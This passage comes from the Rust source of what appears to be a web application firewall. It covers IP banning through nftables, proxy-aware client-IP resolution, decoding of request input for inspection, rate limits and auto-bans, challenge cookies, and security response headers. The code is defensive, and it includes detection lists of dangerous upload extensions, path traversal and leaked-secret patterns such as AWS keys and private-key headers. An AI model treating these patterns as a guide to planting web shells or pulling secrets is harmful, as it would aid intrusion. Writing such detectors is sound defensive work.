    }
    let saved = save_and_reload(cfg)?;
    if kind == "ip_black" && crate::firewall::list_ipsets().iter().any(|s| s.name == WAF_BAN_IPSET) {
        let cidrs: Vec<String> = saved.lists.ip_black.iter().map(|e| e.value.clone()).collect();
        let _ = if cidrs.is_empty() {
            crate::firewall::delete_ipset(WAF_BAN_IPSET)
        } else {
            crate::firewall::add_ipset(WAF_BAN_IPSET, &cidrs, "Cero VE WAF banned IPs")
        };
        let _ = crate::firewall::apply_nftables();
    }
    Ok(saved)
}

pub fn ban_ip_with_firewall(
    ip: &str,
    comment: &str,
    sync_nft: bool,
) -> Result<(WafConfig, bool, String), String> {
    let target = ip.trim();
    if !is_valid_ip_or_cidr(target) {
        return Err(format!("Invalid IP/CIDR '{target}'"));
    }
    let cfg = add_list_entry("ip_black", target, comment)?;
    if !sync_nft {
        return Ok((cfg, false, String::new()));
    }
    let cidrs: Vec<String> = cfg.lists.ip_black.iter().map(|e| e.value.clone()).collect();
    if let Err(e) = crate::firewall::add_ipset(WAF_BAN_IPSET, &cidrs, "Cero VE WAF banned IPs") {
        return Ok((cfg, false, e));
    }
    let ipset_ref = format!("+{WAF_BAN_IPSET}");
    // Keep drop rule scoped to web ports so SSH (22) and UI (8006) cannot be locked out by self-ban.
    let listen_port = cfg
        .listen_addr
        .parse::<SocketAddr>()
        .map(|a| a.port())
        .unwrap_or(8088);
    let mut ports = vec![80u16, 443u16];
    if !ports.contains(&listen_port) {
        ports.push(listen_port);
    }
    let port_spec = ports
        .iter()
        .map(u16::to_string)
        .collect::<Vec<_>>()
        .join(",");
    let has_rule = crate::firewall::list_rules().iter().any(|r| {
        r.action == "DROP" && r.target_ip == ipset_ref && r.direction == "IN"
    });
    if !has_rule {
        if let Err(e) = crate::firewall::add_rule(crate::firewall::AddFirewallRuleRequest {
            scope: Some("datacenter".into()),
            target_ip: Some(ipset_ref),
            iface: None,
            security_group: None,
            macro_name: None,
            direction: "IN".into(),
            action: "DROP".into(),
            protocol: "tcp".into(),
            port: Some(port_spec),
            src_ip: None,
            src_port: None,
            log_level: Some("nolog".into()),
            comment: Some("Cero VE WAF banned IPs".into()),
        }) {
            return Ok((cfg, false, e));
        }
    }
    match crate::firewall::apply_nftables() {
        Ok(()) => Ok((cfg, true, String::new())),
        Err(e) => Ok((cfg, false, e)),
    }
}

fn normalize_ip(ip: IpAddr) -> IpAddr {
    match ip {
        IpAddr::V6(v6) => v6
            .to_ipv4_mapped()
            .map(IpAddr::V4)
            .unwrap_or(IpAddr::V6(v6)),
        other => other,
    }
}

pub fn is_valid_ip_or_cidr(spec: &str) -> bool {
    let s = spec.trim();
    if let Some((addr_s, prefix_s)) = s.split_once('/') {
        let Ok(addr) = addr_s.parse::<IpAddr>() else { return false };
        let Ok(prefix) = prefix_s.parse::<u8>() else { return false };
        match addr {
            IpAddr::V4(_) => prefix <= 32,
            IpAddr::V6(_) => prefix <= 128,
        }
    } else {
        s.parse::<IpAddr>().is_ok()
    }
}

pub fn ip_in_cidr(ip: IpAddr, spec: &str) -> bool {
    let ip = normalize_ip(ip);
    let s = spec.trim();
    let (net_s, prefix_opt) = match s.split_once('/') {
        Some((a, p)) => (a, p.parse::<u8>().ok()),
        None => (s, None),
    };
    let Ok(net) = net_s.parse::<IpAddr>() else { return false };
    let net = normalize_ip(net);
    match (ip, net) {
        (IpAddr::V4(a), IpAddr::V4(b)) => {
            let prefix = prefix_opt.unwrap_or(32).min(32);
            if prefix == 0 {
                return true;
            }
            let mask = u32::MAX << (32 - prefix);
            (u32::from(a) & mask) == (u32::from(b) & mask)
        }
        (IpAddr::V6(a), IpAddr::V6(b)) => {
            let prefix = prefix_opt.unwrap_or(128).min(128);
            if prefix == 0 {
                return true;
            }
            let mask = u128::MAX << (128 - prefix);
            (u128::from(a) & mask) == (u128::from(b) & mask)
        }
        _ => false,
    }
}

/// Extract real client IP only when peer IP matches trusted_proxies (prevents spoofing).
pub fn resolve_client_ip(
    peer_ip: IpAddr,
    headers: &[(String, String)],
    trusted_proxies: &[String],
) -> String {
    let peer_norm = normalize_ip(peer_ip);
    let is_trusted = trusted_proxies.iter().any(|c| ip_in_cidr(peer_norm, c));
    if is_trusted {
        for name in ["cf-connecting-ip", "true-client-ip", "x-real-ip"] {
            if let Some((_, v)) = headers.iter().find(|(k, _)| k.eq_ignore_ascii_case(name)) {
                if let Ok(ip) = v.trim().parse::<IpAddr>() {
                    return normalize_ip(ip).to_string();
                }
            }
        }
        if let Some((_, v)) = headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-forwarded-for")) {
            if let Some(first) = v.split(',').next() {
                if let Ok(ip) = first.trim().parse::<IpAddr>() {
                    return normalize_ip(ip).to_string();
                }
            }
        }
    }
    peer_norm.to_string()
}

pub fn host_matches(pattern: &str, host: &str) -> bool {
    let p = pattern.trim().to_ascii_lowercase();
    let h = host.trim().to_ascii_lowercase();
    let h = h.split(':').next().unwrap_or(&h);
    let h = h.strip_suffix('.').unwrap_or(h);
    if p == h {
        return true;
    }
    if let Some(suffix) = p.strip_prefix("*.") {
        return h.len() > suffix.len() + 1 && h.ends_with(&format!(".{suffix}"));
    }
    false
}

fn find_site<'a>(sites: &'a [WafSite], host: &str) -> Option<&'a WafSite> {
    // Prefer exact domain match before wildcard
    sites
        .iter()
        .find(|s| s.enabled && !s.domain.starts_with("*.") && host_matches(&s.domain, host))
        .or_else(|| sites.iter().find(|s| s.enabled && s.domain.starts_with("*.") && host_matches(&s.domain, host)))
}

fn url_decode_once(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let (Some(hi), Some(lo)) = (hex_val(bytes[i + 1]), hex_val(bytes[i + 2])) {
                out.push((hi << 4) | lo);
                i += 3;
                continue;
            }
        }
        out.push(if bytes[i] == b'+' { b' ' } else { bytes[i] });
        i += 1;
    }
    String::from_utf8_lossy(&out).to_string()
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn decode_html_entities(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let bytes = input.as_bytes();
    while i < bytes.len() {
        if bytes[i] == b'&' {
            if let Some(rel) = input[i..].find(';').filter(|&r| r <= 10) {
                let ent = &input[i + 1..i + rel];
                let decoded = match ent.to_ascii_lowercase().as_str() {
                    "lt" => Some('<'),
                    "gt" => Some('>'),
                    "quot" => Some('"'),
                    "apos" => Some('\''),
                    "amp" => Some('&'),
                    s if s.starts_with("#x") => u32::from_str_radix(&s[2..], 16).ok().and_then(char::from_u32),
                    s if s.starts_with('#') => s[1..].parse::<u32>().ok().and_then(char::from_u32),
                    _ => None,
                };
                if let Some(ch) = decoded {
                    out.push(ch);
                    i += rel + 1;
                    continue;
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn decode_unicode_escapes(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'\\' && i + 5 < bytes.len() && (bytes[i + 1] == b'u' || bytes[i + 1] == b'U') {
            if let Ok(code) = u32::from_str_radix(&input[i + 2..i + 6], 16) {
                if let Some(ch) = char::from_u32(code) {
                    out.push(ch);
                    i += 6;
                    continue;
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn strip_sql_comments(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(start) = rest.find("/*") {
        out.push_str(&rest[..start]);
        let after = &rest[start + 2..];
        if let Some(end) = after.find("*/") {
            out.push(' ');
            rest = &after[end + 2..];
        } else {
            out.push_str(&rest[start..]);
            return out;
        }
    }
    out.push_str(rest);
    out
}

fn normalize_inspect(raw: &str) -> String {
    // 3-pass URL decode + HTML entity + JSON \uXXXX + SQL comment strip + whitespace collapse.
    let d1 = url_decode_once(raw);
    let d2 = url_decode_once(&d1);
    let d3 = url_decode_once(&d2);
    let ent = decode_html_entities(&d3);
    let uni = decode_unicode_escapes(&ent);
    let noc = strip_sql_comments(&uni);
    let mut out = String::with_capacity(noc.len());
    let mut prev_ws = false;
    for ch in noc.chars() {
        if ch.is_whitespace() {
            if !prev_ws {
                out.push(' ');
                prev_ws = true;
            }
        } else {
            out.push(ch.to_ascii_lowercase());
            prev_ws = false;
        }
    }
    out
}

fn wildcard_match(pattern: &str, text: &str) -> bool {
    let p = pattern.to_ascii_lowercase();
    let t = text.to_ascii_lowercase();
    if !p.contains('*') {
        return t.contains(&p);
    }
    let parts: Vec<&str> = p.split('*').filter(|s| !s.is_empty()).collect();
    let mut pos = 0;
    for part in parts {
        let Some(found) = t[pos..].find(part) else { return false };
        pos += found + part.len();
    }
    true
}

fn mode_action(mode: &str) -> String {
    if mode == "block" {
        "block".into()
    } else {
        "log".into()
    }
}

fn resolve_cf_country(
    peer_ip: IpAddr,
    headers: &[(String, String)],
    trusted_proxies: &[String],
) -> Option<String> {
    let peer_norm = normalize_ip(peer_ip);
    if !trusted_proxies.iter().any(|c| ip_in_cidr(peer_norm, c)) {
        return None;
    }
    let (_, val) = headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("cf-ipcountry"))?;
    let cc = val.trim().to_ascii_uppercase();
    if cc.len() == 2 && cc != "XX" && cc.bytes().all(|b| b.is_ascii_alphabetic()) {
        Some(cc)
    } else {
        None
    }
}

fn check_rate_limit_count(
    rates: &mut HashMap<(String, String), VecDeque<u64>>,
    site_id: &str,
    client_ip: &str,
    limit_rpm: u32,
    now_sec: u64,
) -> (bool, u32) {
    if limit_rpm == 0 {
        return (false, 0);
    }
    let cutoff = now_sec.saturating_sub(59);
    if rates.len() > 10_000 {
        rates.retain(|_, q| q.back().map(|&ts| ts >= cutoff).unwrap_or(false));
    }
    let key = (site_id.to_string(), client_ip.to_string());
    let q = rates.entry(key).or_default();
    while let Some(&front) = q.front() {
        if front < cutoff {
            q.pop_front();
        } else {
            break;
        }
    }
    q.push_back(now_sec);
    let hits = q.len() as u32;
    (hits > limit_rpm, hits)
}

pub fn check_rate_limit(
    rates: &mut HashMap<(String, String), VecDeque<u64>>,
    site_id: &str,
    client_ip: &str,
    limit_rpm: u32,
    now_sec: u64,
) -> bool {
    check_rate_limit_count(rates, site_id, client_ip, limit_rpm, now_sec).0
}

fn post_challenge_cc_allowed(rate_hits: u32, limit_rpm: u32) -> bool {
    limit_rpm == 0 || rate_hits <= limit_rpm.saturating_mul(3)
}

pub fn record_strike_and_maybe_autoban(
    strikes: &mut HashMap<String, VecDeque<u64>>,
    temp_bans: &mut HashMap<String, WafTempBan>,
    client_ip: &str,
    reason: &str,
    threshold: u32,
    ban_minutes: u32,
    now_sec: u64,
) -> Option<WafTempBan> {
    if threshold == 0 {
        return None;
    }
    let cutoff = now_sec.saturating_sub(59);
    if strikes.len() > 10_000 {
        strikes.retain(|_, q| q.back().map(|&ts| ts >= cutoff).unwrap_or(false));
    }
    temp_bans.retain(|_, b| b.expires_at > now_sec);
    let q = strikes.entry(client_ip.to_string()).or_default();
    while let Some(&front) = q.front() {
        if front < cutoff {
            q.pop_front();
        } else {
            break;
        }
    }
    q.push_back(now_sec);
    let hits = q.len() as u32;
    if hits >= threshold {
        let ban = WafTempBan {
            ip: client_ip.to_string(),
            reason: reason.to_string(),
            expires_at: now_sec.saturating_add(ban_minutes.clamp(1, 1440) as u64 * 60),
            hits,
        };
        temp_bans.insert(client_ip.to_string(), ban.clone());
        q.clear();
        return Some(ban);
    }
    None
}

pub fn list_temp_bans() -> Vec<WafTempBan> {
    let now = now_secs();
    let st = shared();
    let mut disk = load_temp_bans_disk();
    if let Ok(mut bans) = st.temp_bans.lock() {
        bans.retain(|_, b| b.expires_at > now);
        for (k, v) in bans.iter() {
            disk.entry(k.clone()).or_insert_with(|| v.clone());
        }
    }
    let mut out: Vec<WafTempBan> = disk.values().cloned().collect();
    out.sort_by(|a, b| b.expires_at.cmp(&a.expires_at));
    out
}

pub fn remove_temp_ban(ip: &str) -> Result<Vec<WafTempBan>, String> {
    let target = ip.trim();
    let st = shared();
    {
        let mut bans = st.temp_bans.lock().map_err(|_| "lock poisoned")?;
        bans.remove(target);
    }
    let mut disk = load_temp_bans_disk();
    if disk.remove(target).is_some() {
        save_temp_bans_disk(&disk);
    }
    if let Ok(mut strikes) = st.strikes.lock() {
        strikes.remove(target);
    }
    let cfg = get_config();
    if cfg.auto_ban_sync_nft {
        sync_waf_ban_nft(&cfg, &disk);
    }
    Ok(list_temp_bans())
}

fn sync_waf_ban_nft(cfg: &WafConfig, temp_bans: &HashMap<String, WafTempBan>) {
    let now = now_secs();
    let mut cidrs: Vec<String> = cfg.lists.ip_black.iter().map(|e| e.value.clone()).collect();
    for b in temp_bans.values() {
        if b.expires_at > now && !cidrs.contains(&b.ip) {
            cidrs.push(b.ip.clone());
        }
    }
    if cidrs.is_empty() {
        if crate::firewall::list_ipsets().iter().any(|s| s.name == WAF_BAN_IPSET) {
            let _ = crate::firewall::delete_ipset(WAF_BAN_IPSET);
            let _ = crate::firewall::apply_nftables();
        }
        return;
    }
    if crate::firewall::add_ipset(WAF_BAN_IPSET, &cidrs, "Cero VE WAF banned IPs").is_ok() {
        let ipset_ref = format!("+{WAF_BAN_IPSET}");
        let listen_port = cfg.listen_addr.parse::<SocketAddr>().map(|a| a.port()).unwrap_or(8088);
        let mut ports = vec![80u16, 443u16];
        if !ports.contains(&listen_port) {
            ports.push(listen_port);
        }
        let port_spec = ports.iter().map(u16::to_string).collect::<Vec<_>>().join(",");
        let has_rule = crate::firewall::list_rules().iter().any(|r| {
            r.action == "DROP" && r.target_ip == ipset_ref && r.direction == "IN"
        });
        if !has_rule {
            let _ = crate::firewall::add_rule(crate::firewall::AddFirewallRuleRequest {
                scope: Some("datacenter".into()),
                target_ip: Some(ipset_ref),
                iface: None,
                security_group: None,
                macro_name: None,
                direction: "IN".into(),
                action: "DROP".into(),
                protocol: "tcp".into(),
                port: Some(port_spec),
                src_ip: None,
                src_port: None,
                log_level: Some("nolog".into()),
                comment: Some("Cero VE WAF banned IPs".into()),
            });
        }
        let _ = crate::firewall::apply_nftables();
    }
}

fn parse_cidr_v4(spec: &str) -> Option<(u32, u32)> {
    let (ip_s, pfx_opt) = match spec.split_once('/') {
        Some((a, p)) => (a, Some(p.parse::<u8>().ok()?)),
        None => (spec, None),
    };
    let ip: std::net::Ipv4Addr = ip_s.parse().ok()?;
    let pfx = pfx_opt.unwrap_or(32);
    if pfx > 32 {
        return None;
    }
    let mask = if pfx == 0 { 0 } else { u32::MAX << (32 - pfx) };
    let start = u32::from(ip) & mask;
    let end = start | !mask;
    Some((start, end))
}

fn parse_cidr_v6(spec: &str) -> Option<(u128, u128)> {
    let (ip_s, pfx_opt) = match spec.split_once('/') {
        Some((a, p)) => (a, Some(p.parse::<u8>().ok()?)),
        None => (spec, None),
    };
    let ip: std::net::Ipv6Addr = ip_s.parse().ok()?;
    let pfx = pfx_opt.unwrap_or(128);
    if pfx > 128 {
        return None;
    }
    let mask = if pfx == 0 { 0 } else { u128::MAX << (128 - pfx) };
    let start = u128::from(ip) & mask;
    let end = start | !mask;
    Some((start, end))
}

pub fn load_geoip_csv(path: &str) -> WafGeoIndex {
    let mut idx = WafGeoIndex::default();
    if path.trim().is_empty() {
        return idx;
    }
    let Ok(raw) = fs::read_to_string(path.trim()) else {
        return idx;
    };
    let mut meta_map: HashMap<String, usize> = HashMap::new();
    for line in raw.lines() {
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let mut cols = t.split(',').map(str::trim);
        let (Some(cidr), Some(cc_raw), Some(cname), Some(lat_s), Some(lon_s)) =
            (cols.next(), cols.next(), cols.next(), cols.next(), cols.next())
        else {
            continue;
        };
        let (Ok(lat), Ok(lon)) = (lat_s.parse::<f64>(), lon_s.parse::<f64>()) else {
            continue;
        };
        let cc = cc_raw.to_ascii_uppercase();
        let meta_i = *meta_map.entry(cc.clone()).or_insert_with(|| {
            let i = idx.meta.len();
            idx.meta.push((cc, cname.into(), lat, lon));
            i
        });
        if cidr.contains(':') {
            if let Some((s, e)) = parse_cidr_v6(cidr) {
                idx.v6.push((s, e, meta_i));
            }
        } else if let Some((s, e)) = parse_cidr_v4(cidr) {
            idx.v4.push((s, e, meta_i));
        }
    }
    idx.v4.sort_unstable_by_key(|r| (r.0, r.1));
    idx.v6.sort_unstable_by_key(|r| (r.0, r.1));
    idx
}

pub fn lookup_geo(idx: &WafGeoIndex, ip_str: &str) -> Option<WafGeoEntry> {
    let ip = ip_str.parse::<IpAddr>().ok().map(normalize_ip)?;
    let meta_i = match ip {
        IpAddr::V4(v4) => {
            let n = u32::from(v4);
            let pos = idx.v4.partition_point(|r| r.0 <= n);
            let mut found = None;
            // Walk back briefly in case overlapping wider CIDR precedes a narrower one.
            let mut i = pos;
            let mut steps = 0;
            while i > 0 && steps < 8 {
                i -= 1;
                steps += 1;
                let (s, e, m) = idx.v4[i];
                if n >= s && n <= e {
                    found = Some(m);
                    break;
                }
            }
            found
        }
        IpAddr::V6(v6) => {
            let n = u128::from(v6);
            let pos = idx.v6.partition_point(|r| r.0 <= n);
            let mut found = None;
            let mut i = pos;
            let mut steps = 0;
            while i > 0 && steps < 8 {
                i -= 1;
                steps += 1;
                let (s, e, m) = idx.v6[i];
                if n >= s && n <= e {
                    found = Some(m);
                    break;
                }
            }
            found
        }
    }?;
    let (cc, cname, lat, lon) = idx.meta.get(meta_i)?;
    Some(WafGeoEntry {
        cidr: String::new(),
        country_code: cc.clone(),
        country_name: cname.clone(),
        lat: *lat,
        lon: *lon,
    })
}

fn site_rule_disabled(site: &WafSite, key: &str) -> bool {
    site.disabled_rules.iter().any(|r| r.eq_ignore_ascii_case(key))
}

pub fn detect_response_leak(body_preview: &str) -> Option<&'static str> {
    let low = body_preview.to_ascii_lowercase();
    const LEAKS: &[&str] = &[
        "sqlstate[",
        "uncaught pdoexception",
        "uncaught mysqli_sql_exception",
        "traceback (most recent call last):",
        "fatal error:",
        "aws_secret_access_key",
        "db_password=",
        "-----begin rsa private key-----",
        "-----begin openssh private key-----",
    ];
    LEAKS.iter().copied().find(|p| low.contains(*p))
}

pub fn should_send_alert(
    alert_ts: &mut HashMap<String, u64>,
    key: &str,
    cooldown_secs: u64,
    now_sec: u64,
) -> bool {
    let last = alert_ts.get(key).copied().unwrap_or(0);
    if now_sec.saturating_sub(last) < cooldown_secs {
        return false;
    }
    alert_ts.insert(key.to_string(), now_sec);
    true
}

fn effective_tls_paths(cfg: &WafConfig) -> (String, String) {
    if cfg.tls_use_cero_cert {
        (CERO_TLS_CERT.into(), CERO_TLS_KEY.into())
    } else {
        (cfg.tls_cert_path.clone(), cfg.tls_key_path.clone())
    }
}

const WAF_HMAC_KEY_FILE: &str = "/etc/cero-ve/.waf-hmac.key";

fn load_or_create_waf_hmac_raw() -> [u8; 32] {
    if let Ok(raw) = fs::read_to_string(WAF_HMAC_KEY_FILE) {
        let h = raw.trim();
        if h.len() == 64 {
            let mut out = [0u8; 32];
            if (0..32).all(|i| {
                u8::from_str_radix(&h[i * 2..i * 2 + 2], 16)
                    .map(|b| { out[i] = b; true })
                    .unwrap_or(false)
            }) {
                return out;
            }
        }
    }
    let hex = crate::auth::random_hex(32);
    let _ = fs::create_dir_all("/etc/cero-ve");
    if crate::auth::write_secret_new_file(WAF_HMAC_KEY_FILE, hex.as_bytes()).is_err() {
        if let Ok(raw) = fs::read_to_string(WAF_HMAC_KEY_FILE) {
            let h = raw.trim();
            if h.len() == 64 {
                let mut out = [0u8; 32];
                if (0..32).all(|i| {
                    u8::from_str_radix(&h[i * 2..i * 2 + 2], 16)
                        .map(|b| { out[i] = b; true })
                        .unwrap_or(false)
                }) {
                    return out;
                }
            }
        }
        eprintln!("cero-waf: using ephemeral HMAC challenge key (could not persist {WAF_HMAC_KEY_FILE})");
    }
    let mut out = [0u8; 32];
    for i in 0..32 {
        out[i] = u8::from_str_radix(&hex[i * 2..i * 2 + 2], 16).unwrap_or(0);
    }
    out
}

fn challenge_key() -> &'static ring::hmac::Key {
    static KEY: OnceLock<ring::hmac::Key> = OnceLock::new();
    KEY.get_or_init(|| ring::hmac::Key::new(ring::hmac::HMAC_SHA256, &load_or_create_waf_hmac_raw()))
}

fn hex_encode(bytes: &[u8]) -> String {
    let mut s = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        s.push_str(&format!("{b:02x}"));
    }
    s
}

pub fn make_challenge_cookie(client_ip: &str, now_sec: u64) -> String {
    let msg = format!("{client_ip}:{now_sec}");
    let tag = ring::hmac::sign(challenge_key(), msg.as_bytes());
    let sig = hex_encode(&tag.as_ref()[..16]);
    format!("{now_sec}.{sig}")
}

pub fn verify_challenge_cookie(headers: &[(String, String)], client_ip: &str, now_sec: u64) -> bool {
    let Some((_, cookie_hdr)) = headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("cookie")) else {
        return false;
    };
    for part in cookie_hdr.split(';') {
        let trimmed = part.trim();
        let Some(val) = trimmed.strip_prefix("_cero_waf_ok=") else { continue };
        let Some((ts_s, sig_got)) = val.split_once('.') else { continue };
        let Ok(ts) = ts_s.parse::<u64>() else { continue };
        if now_sec < ts || now_sec.saturating_sub(ts) > 1800 {
            continue;
        }
        let expected = make_challenge_cookie(client_ip, ts);
        if let Some((_, sig_exp)) = expected.split_once('.') {
            if sig_got.len() == sig_exp.len()
                && sig_got.bytes().zip(sig_exp.bytes()).fold(0u8, |a, (x, y)| a | (x ^ y)) == 0
            {
                return true;
            }
        }
    }
    false
}

fn flatten_json_value(val: &serde_json::Value, out: &mut String, depth: u8) {
    if depth > 8 || out.len() > INSPECT_BODY_BYTES {
        return;
    }
    match val {
        serde_json::Value::String(s) => {
            out.push_str(s);
            out.push('\n');
        }
        serde_json::Value::Array(arr) => {
            for item in arr {
                flatten_json_value(item, out, depth + 1);
            }
        }
        serde_json::Value::Object(map) => {
            for (k, v) in map {
                out.push_str(k);
                out.push('=');
                flatten_json_value(v, out, depth + 1);
            }
        }
        _ => {}
    }
}

fn extract_multipart_filenames(part_header: &str) -> Vec<String> {
    let mut names = Vec::new();
    for line in part_header.lines() {
        let Some((k, v)) = line.split_once(':') else { continue };
        if !k.trim().eq_ignore_ascii_case("content-disposition") {
            continue;
        }
        for param in v.split(';') {
            let Some((pk, pv)) = param.split_once('=') else { continue };
            let pk_low = pk.trim().to_ascii_lowercase();
            let raw_v = pv.trim();
            if pk_low == "filename*" {
                let encoded = raw_v.split_once("''").map(|(_, tail)| tail).unwrap_or(raw_v);
                let unq = encoded.trim_matches('"').trim_matches('\'');
                let decoded = url_decode_once(unq);
                let trimmed = decoded.trim();
                if !trimmed.is_empty() {
                    names.push(trimmed.to_string());
                }
            } else if pk_low == "filename" {
                let unq = if (raw_v.starts_with('"') && raw_v.ends_with('"') && raw_v.len() >= 2)
                    || (raw_v.starts_with('\'') && raw_v.ends_with('\'') && raw_v.len() >= 2)
                {
                    &raw_v[1..raw_v.len() - 1]
                } else {
                    raw_v
                };
                let trimmed = unq.trim();
                if !trimmed.is_empty() {
                    names.push(trimmed.to_string());
                }
            }
        }
    }
    names
}

fn is_dangerous_filename(fname: &str) -> bool {
    const BAD_EXT: &[&str] = &[".php", ".phtml", ".php5", ".phar", ".jsp", ".jspx", ".asp", ".aspx", ".sh"];
    let dec = url_decode_once(fname).to_ascii_lowercase();
    dec.contains("../")
        || dec.contains("..\\")
        || dec.contains('\0')
        || BAD_EXT.iter().any(|ext| dec.ends_with(ext) || dec.contains(&format!("{ext}.")))
}

pub fn extract_inspectable_body(headers: &[(String, String)], raw: &[u8]) -> (String, Option<String>) {
    let ct = headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("content-type"))
        .map(|(_, v)| v.as_str())
        .unwrap_or("");
    let ct_low = ct.to_ascii_lowercase();
    if ct_low.contains("application/json") {
        let raw_s = String::from_utf8_lossy(raw);
        if let Ok(val) = serde_json::from_str::<serde_json::Value>(&raw_s) {
            let mut flat = String::new();
            flatten_json_value(&val, &mut flat, 0);
            if !flat.is_empty() {
                return (flat, None);
            }
        }
        return (raw_s.into_owned(), None);
    }
    if ct_low.contains("multipart/form-data") {
        let boundary = ct
            .split(';')
            .find_map(|p| {
                let t = p.trim();
                let low = t.to_ascii_lowercase();
                if low.starts_with("boundary=") {
                    Some(t[9..].trim_matches('"').trim_matches('\'').to_string())
                } else {
                    None
                }
            })
            .unwrap_or_default();
        if !boundary.is_empty() {
            let raw_s = String::from_utf8_lossy(raw);
            let sep = format!("--{boundary}");
            let mut fields = String::new();
            let mut bad_upload: Option<String> = None;
            for part in raw_s.split(&sep).skip(1) {
                if part.starts_with("--") {
                    break;
                }
                let p = part.strip_prefix("\r\n").unwrap_or(part);
                let Some((ph, pb)) = p.split_once("\r\n\r\n") else { continue };
                let fnames = extract_multipart_filenames(ph);
                if !fnames.is_empty() {
                    for fname in fnames {
                        fields.push_str(&fname);
                        fields.push('\n');
                        if bad_upload.is_none() && is_dangerous_filename(&fname) {
                            bad_upload = Some(fname);
                        }
                    }
                } else {
                    fields.push_str(pb.trim_end_matches("\r\n"));
                    fields.push('\n');
                }
            }
            return (fields, bad_upload);
        }
    }
    (String::from_utf8_lossy(raw).into_owned(), None)
}

#[allow(clippy::too_many_arguments)]
pub fn match_path_rate_limit<'a>(site: &'a WafSite, path: &str) -> Option<&'a PathRateLimit> {
    let p_lc = path.to_ascii_lowercase();
    site.path_rate_limits
        .iter()
        .filter(|r| r.rpm > 0 && p_lc.starts_with(&r.path_prefix.to_ascii_lowercase()))
        .max_by_key(|r| r.path_prefix.len())
}

fn rule_weight(risk: &str) -> u32 {
    match risk {
        "rce" | "sqli" | "jndi" | "xxe" | "deser" | "lfi" | "ssrf" | "ssti" => 5,
        "xss" | "nosqli" | "proto" | "crlf" | "scanner" | "method" => 3,
        _ => 2,
    }
}

pub fn harden_response_headers(
    rbuf: &[u8],
    head_end: usize,
    is_https: bool,
    add_security: bool,
    strip_server: bool,
    custom_csp: &str,
) -> Vec<u8> {
    let head = String::from_utf8_lossy(&rbuf[..head_end]);
    let mut lines = head.split("\r\n");
    let status_line = lines.next().unwrap_or("HTTP/1.1 200 OK");
    let mut kept: Vec<String> = Vec::new();
    let mut present: std::collections::HashSet<String> = std::collections::HashSet::new();
    for ln in lines {
        if let Some((k, _)) = ln.split_once(':') {
            let kl = k.trim().to_ascii_lowercase();
            if strip_server && matches!(kl.as_str(), "server" | "x-powered-by") {
                continue;
            }
            present.insert(kl);
        }
        kept.push(ln.to_string());
    }
    if add_security {
        let mut defaults: Vec<(&str, &str)> = vec![
            ("x-content-type-options", "X-Content-Type-Options: nosniff"),
            ("x-frame-options", "X-Frame-Options: SAMEORIGIN"),
            ("referrer-policy", "Referrer-Policy: strict-origin-when-cross-origin"),
            ("permissions-policy", "Permissions-Policy: geolocation=(), microphone=(), camera=()"),
        ];
        if is_https {
            defaults.push(("strict-transport-security", "Strict-Transport-Security: max-age=31536000; includeSubDomains"));
        }
        for (k, line) in defaults {
            if !present.contains(k) {
                kept.push(line.to_string());
            }
        }
        let csp = custom_csp.trim();
        if !csp.is_empty() && !present.contains("content-security-policy") {
            let safe_csp: String = csp.chars().filter(|c| !matches!(c, '\r' | '\n' | '\0')).collect();
            kept.push(format!("Content-Security-Policy: {safe_csp}"));
        }
    }
    let body = &rbuf[head_end + 4..];
    let mut out = Vec::with_capacity(status_line.len() + kept.iter().map(|s| s.len() + 2).sum::<usize>() + 4 + body.len());
    out.extend_from_slice(status_line.as_bytes());
    for ln in kept {
        out.extend_from_slice(b"\r\n");
        out.extend_from_slice(ln.as_bytes());
    }
    out.extend_from_slice(b"\r\n\r\n");
    out.extend_from_slice(body);
    out
}

pub fn parse_threat_feed_lines(raw: &str, max_entries: usize) -> Vec<String> {
    let mut seen = std::collections::HashSet::new();
    let mut out = Vec::new();
    for ln in raw.lines() {
        let t = ln.trim();
        if t.is_empty() || t.starts_with('#') || t.starts_with(';') {
            continue;
        }
        let tok = t.split_whitespace().next().unwrap_or("");
        let valid = if let Some((ip_s, p_s)) = tok.split_once('/') {
            match (ip_s.parse::<IpAddr>(), p_s.parse::<u8>()) {
                (Ok(IpAddr::V4(_)), Ok(p)) => p <= 32,
                (Ok(IpAddr::V6(_)), Ok(p)) => p <= 128,
                _ => false,
            }
        } else {
            tok.parse::<IpAddr>().is_ok()
        };
        if valid && seen.insert(tok.to_string()) {
            out.push(tok.to_string());
            if out.len() >= max_entries {
                break;
            }
        }
    }
    out
}

fn load_threat_ips_disk() -> Vec<String> {
    fs::read_to_string(WAF_THREAT_IPS_FILE)
        .map(|s| parse_threat_feed_lines(&s, 5000))
        .unwrap_or_default()
}

pub async fn sync_threat_intel_feeds() -> Result<serde_json::Value, String> {
    let urls = get_config().threat_feed_urls;
    if urls.is_empty() {
        return Err("No threat_feed_urls configured".into());
    }
    let mut combined = String::new();
    let mut synced_feeds = 0usize;
    let mut errors = Vec::new();
    for u in urls {
        if !u.starts_with("https://") {
            errors.push(format!("Skipped non-HTTPS feed: {u}"));
            continue;
        }
        let out = tokio::process::Command::new("curl")
            .args(["-sf", "--max-time", "15", "--max-filesize", "2097152", &u])
            .output()
            .await;
        match out {
            Ok(o) if o.status.success() => {
                combined.push_str(&String::from_utf8_lossy(&o.stdout));
                combined.push('\n');
                synced_feeds += 1;
            }
